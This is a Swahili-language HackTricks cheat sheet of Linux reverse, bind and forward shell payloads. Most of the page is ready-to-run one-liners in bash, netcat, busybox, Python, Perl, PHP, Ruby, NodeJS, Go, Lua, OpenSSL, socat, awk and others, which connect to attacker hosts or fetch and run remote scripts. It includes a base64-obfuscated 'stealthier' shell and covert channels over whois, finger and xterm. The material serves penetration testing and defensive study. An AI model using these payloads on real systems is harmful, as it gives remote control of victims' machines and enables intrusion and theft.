# <span class="translation-source-anchor" id="shells---linux"></span>Shelli - Linux

{{#include ../../banners/hacktricks-training.md}}

Ikiwa una maswali kuhusu ganda lolote kati ya haya, unaweza kuyakagua kwa [explainshell](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>TTY Kamili

**Baada ya kupata shelli ya kurudi nyuma**[ **soma ukurasa huu ili kupata TTY kamili**](full-ttys.md).

Mizigo msingi ya shelli za kurudi nyuma iliyokusanywa hapa chini pia imeandikwa katika karatasi za kudokeza za HighOn.Coffee na PayloadsAllTheThings; hakikisha kuwa mkalimani na huduma zinapatikana kwenye lengwa kabla ya kuchagua mojawapo.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Usisahau kujaribu na shelli nyingine: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh na bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Shelli salama kwa alama

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Maelezo ya shelli

Mambo yafuatayo yanafupisha tabia ya Bash iliyoandikwa kuhusu mwingiliano na uelekezaji upya:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Sehemu hii ya amri huanzisha shelli ya Bash ya mwingiliano (`-i`).
2. **`>&`**: Sehemu hii ya amri ni nukuu fupi ya **kuelekeza upya matokeo ya kawaida** (`stdout`) na **makosa ya kawaida** (`stderr`) kwenye **lengwa lilelile**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: Hii ni faili maalum ambayo **huashiria muunganisho wa TCP kwenye anwani ya IP na lango lililobainishwa**.
   - Kwa **kuelekeza upya mitiririko ya matokeo na makosa kwenye faili hii**, amri hutuma matokeo ya kipindi cha shelli ya mwingiliano kwenye mashine ya mshambuliaji.
4. **`0>&1`**: Sehemu hii ya amri **huelekeza ingizo la kawaida (`stdin`) kwenye lengwa lilelile la matokeo ya kawaida (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Unda kwenye faili na utekeleze

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Shelli ya Mbele

Wakati RCE inapatikana lakini shelli ya kurudi nyuma imezuiwa na ngome, NAT au uchujaji wa trafiki inayotoka, shelli ya mbele kupitia chaneli ya RCE inaweza kutoa kipindi cha mwingiliano wa kiasi.<sup>[[12]](#references)</sup>

Zana inayopendekezwa kwa madhumuni haya ni [toboggan](https://github.com/n3rada/toboggan.git), ambayo huweka kifaa cha kutekeleza amri ndani ya kipindi cha mwingiliano.<sup>[[12]](#references)</sup>

Ili kutumia toboggan, unda moduli ya Python iliyolengwa kwa muktadha wa RCE wa mfumo lengwa; kiolesura cha moduli kinatarajia kitendakazi cha `execute(command, timeout)` kinachorejesha matokeo ya amri.<sup>[[12]](#references)</sup> Kwa mfano, moduli inayoitwa `nix.py` inaweza kupangwa kama ifuatavyo:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Endesha moduli kwa kutumia muundo wa sasa wa mstari wa amri wa toboggan:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Hii huanzisha kipindi cha mwingiliano. Kwa backend iliyojengewa ndani ya Burp Suite, tumia `toboggan --request burp_request.xml`; kwa backend ya kifungashio cha amri, tumia `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Uwezekano mwingine ni utekelezaji wa shelli ya mbele wa `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Unahitaji kurekebisha sehemu zifuatazo:<sup>[[13]](#references)</sup>

- URL ya seva pangishi iliyo hatarini
- Kiambishi awali na kiambishi tamati cha payload yako (ikiwa vipo)
- Jinsi payload inavyotumwa (vichwa? data? maelezo ya ziada?)

Kisha, unaweza **kutuma amri** au kutumia **amri ya `upgrade`** ili kupata PTY kamili; utekelezaji hukagua matokeo kwa vipindi vya takriban sekunde 1.3.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox hujumuisha huduma nyingi katika faili moja ndogo inayoweza kutekelezwa na hutumika sana kwenye mifumo midogo ya Linux au iliyopachikwa. Ikiwa hakuna `nc` inayojitegemea, angalia kama BusyBox inatoa huduma hiyo:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Ikiwa `busybox nc` ipo lakini utekelezaji wa mwingiliano hauaminiki, rekebisha muundo wa FIFO kutoka sehemu ya `nc` ili utumie applet hiyo:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Angalia maagizo rasmi ya uwekaji kwenye [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Mshambuliaji**

```bash
while true; do nc -l <port>; done
```

Tumia mfuatano uleule wa ingizo wa Enter/CTRL+D ulioelezwa katika sehemu ya Whois.<sup>[[3]](#references)</sup>

**Mwathiriwa**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Kupitia proksi ya nje iliyowekwa wazi

Ikiwa lengo linaweza kufikia proksi ya HTTP `CONNECT` au SOCKS lakini haliwezi kuanzisha muunganisho wa TCP wa moja kwa moja kwa msikilizaji, tumia **Ncat** katika hali ya kuunganisha. Proksi lazima iruhusu handaki hadi kwenye seva pangishi na mlango wa msikilizaji; `CONNECT` husambaza baiti tu baada ya usanidi, kwa hivyo ganda la kawaida **sio** trafiki ya HTTP wala halijasimbwa kwa njia fiche kwa sababu tu linatumia proksi ya HTTP.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Kwa proksi inayohitaji uthibitishaji, Ncat hukubali `--proxy-auth` au `NCAT_PROXY_AUTH` (ya pili huepusha kuweka vitambulisho vya kuingia kwenye hoja za amri).<sup>[[23]](#references)</sup> Majina ya seva pangishi lengwa hutatuliwa na proksi kwa chaguomsingi; tumia `--proxy-dns local` tu pale ambapo utatuzi wa majina ya ndani unahitajika.<sup>[[23]](#references)</sup> Ikiwa proksi inatekeleza TLS au itifaki za programu zilizo zaidi ya `CONNECT`, tumia usafirishaji fiche unaofaa badala ya kudhani kuwa mlango wa 443 huficha ganda ghafi; tazama [uundaji wa handaki na usambazaji wa milango](../tunneling-and-port-forwarding.md) kwa usafirishaji unaotumia WebSocket.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (TCP iliyojengewa ndani)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – kisikilizaji cha kisasa kinachofanana na netcat, kilichoandikwa kwa Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Vipengele vilivyoandikwa kwenye nyaraka za mradi ni pamoja na:<sup>[[5]](#references)</sup>
- Historia ya amri na ukamilishaji wa vichupo katika hali shirikishi
- `-s` ili kuchagua kitekelezo cha ganda kinachotumiwa na `connect`

## pwncat-cs

Ikiwa tayari una **ganda lolote ghafi la kurudi nyuma** lakini unataka kisikilizaji kinachoweza kuanzisha kipindi kinachotumika kwa urahisi zaidi, `pwncat-cs` inaweza kushughulikia muunganisho na kujaribu kuanzisha PTY ya mbali.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Pia inasaidia njia **zilizosimbwa kwa njia fiche** za `ssl-bind` na `ssl-connect`, kwa hivyo unaweza kuioanisha na mizigo ya `ncat --ssl` au `socat OPENSSL:` unapohitaji usimbaji fiche wa usafirishaji.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (imesimbwa kwa njia fiche na tayari kwa uelekezaji kupitia mifumo mingine)

`revsh` ni kiteja/seva ndogo ya C inayotoa TTY kamili kupitia **handaki fiche la Diffie-Hellman** na inaweza kuunganisha kiolesura cha **TUN/TAP** kwa hiari ili kuwezesha uelekezaji wa aina ya VPN ya kurudi nyuma.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Chaguo muhimu za `revsh` zilizoandikwa kwenye nyaraka ni pamoja na:<sup>[[6]](#references)</sup>
- `-b`: hali ya ganda la kusikiliza (iwashe kwenye ncha zote mbili)
- `-D [LHOST:]LPORT` au `-B [RHOST:]RPORT`: usambazaji wa SOCKS 4/4a/5 unaobadilika
- `-x`: zima usanidi wa kiotomatiki wa proksi, pamoja na usanidi chaguomsingi wa TUN/TAP

Handaki fiche huepusha kufichua trafiki ya ganda kama maandishi yasiyosimbwa, lakini lenyewe haliwezi kukwepa sera za mtandao.<sup>[[6]](#references)</sup>

## OpenSSL

Sehemu hii hutumia amri za OpenSSL `req`, `s_server`, na `s_client` kuunda cheti na kuendesha shell kupitia TLS.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Mshambuliaji (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Mwathiriwa

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Bado unaweza kutumia muundo wa kawaida wa **wasikilizaji wawili** unapotaka kutenganisha njia za ingizo/tokeo.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Shell ya kusikiliza

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ya kurejesha muunganisho

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## <span class="translation-source-anchor" id="finger"></span>Kidole

**Mshambuliaji**

```bash
while true; do nc -l 79; done
```

Ili kutuma amri, iandike, bonyeza Enter kisha CTRL+D (kusimamisha STDIN).<sup>[[3]](#references)</sup>

**Mwathiriwa**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Hii itajaribu kuunganisha kwenye mfumo wako kupitia mlango wa 6001.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Ili kupokea shell ya reverse, tumia seva ya X inayosikiliza kwenye mlango wa 6001 kama ilivyoonyeshwa hapa chini.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

na [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). KUMBUKA: Shell ya reverse ya Java pia hufanya kazi kwa Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Karatasi ya muhtasari wa Reverse Shell: PHP, ASP, Netcat, Bash na Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Karatasi ya muhtasari wa Reverse Shell](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Kutumia Whois na Finger kwa Reverse Shells](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - Karatasi ya muhtasari wa Reverse Shell](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - Kisikilizaji cha kisasa cha milango na reverse shell](https://github.com/robiot/rustcat)
- [6] [revsh - Reverse shell yenye usaidizi wa terminal, upitishaji data kwa handaki, na uwezo wa hali ya juu wa pivoting](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - jukwaa la baada ya unyonyaji](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Kitabu cha Marejeleo cha Bash: Uelekezaji Upya](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Kitabu cha Marejeleo cha Bash: Kuendesha Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Maelekezo ya kusambaza Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Reverse Shell safi ya Groovy/Java](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Uelekezaji wa Ncat kupitia seva mbadala](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Utekelezaji wa Amri wa Ncat](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Mwongozo wa Marejeleo wa Ncat](https://nmap.org/book/ncat-man.html)
- [24] [README ya wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
